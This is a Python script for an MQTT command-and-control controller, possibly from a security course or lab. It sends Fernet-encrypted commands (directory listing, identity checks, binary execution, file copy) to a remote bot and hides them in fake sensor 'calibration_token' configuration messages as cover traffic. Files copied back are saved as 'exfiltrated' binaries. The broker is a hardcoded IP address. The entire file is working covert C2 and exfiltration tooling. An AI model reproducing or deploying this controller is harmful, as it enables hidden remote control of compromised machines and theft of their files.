import paho.mqtt.client as mqtt
import json
import time
import base64
import random
from cryptography.fernet import Fernet
import threading

# --- CONFIGURATION ---
BROKER = "147.32.82.209"
PORT = 1883
TOPIC = "sensors"
# MUST MATCH THE BOT'S KEY EXACTLY
FIXED_KEY = b'Z7w1p8xR9aB2c3d4E5f6G7h8I9j0kLmN_oPqRsTuVwX='

cipher = Fernet(FIXED_KEY)

def encrypt_payload(data):
    return cipher.encrypt(data.encode()).decode()

def decrypt_payload(token):
    try:
        return cipher.decrypt(token.encode()).decode()
    except Exception:
        return None

def on_message(client, userdata, msg):
    try:
        payload = json.loads(msg.payload.decode())
        if "calibration_token" in payload:
            decrypted = decrypt_payload(payload["calibration_token"])
            
            if decrypted and decrypted.startswith("RES:"):
                response_content = decrypted[4:] # Strip "RES:"
                
                # Check if it's a file download
                if response_content.startswith("FILE_START:"):
                    file_b64 = response_content.split("FILE_START:")[1]
                    file_data = base64.b64decode(file_b64)
                    filename = f"exfiltrated_{int(time.time())}.bin"
                    with open(filename, "wb") as f:
                        f.write(file_data)
                    print(f"\n[+] File received and saved as {filename}")
                else:
                    print(f"\n[+] RESPONSE FROM BOT:\n{response_content}")
                
                print("\nCommand > ", end="", flush=True)
    except Exception:
        pass

def mqtt_listener(client):
    client.loop_forever()

def generate_cover_traffic(encrypted_cmd):
    """Mimics a 'Controller' updating sensor configurations."""
    return json.dumps({
        "device_id": "admin_console",
        "timestamp": time.time(),
        "type": "config_update",
        "status": "active",
        "calibration_token": encrypted_cmd # The hidden command
    })

def main():
    client = mqtt.Client()
    client.on_message = on_message
    client.connect(BROKER, PORT, 60)
    client.subscribe(TOPIC)

    # Start listener in background thread
    t = threading.Thread(target=mqtt_listener, args=(client,))
    t.daemon = True
    t.start()

    print("--- MQTT C&C Controller ---")
    print("Commands: PING, W, LS <dir>, ID, EXEC <bin>, COPY <file>, EXIT")
    
    while True:
        cmd = input("Command > ").strip()
        if cmd.upper() == "EXIT":
            break
        
        if not cmd:
            continue

        # Prefix with CMD: so bot knows it's a request
        encrypted_cmd = encrypt_payload(f"CMD:{cmd}")
        payload = generate_cover_traffic(encrypted_cmd)
        
        client.publish(TOPIC, payload)
        # Give a small delay to allow message to send
        time.sleep(0.5)

if __name__ == "__main__":
    main()
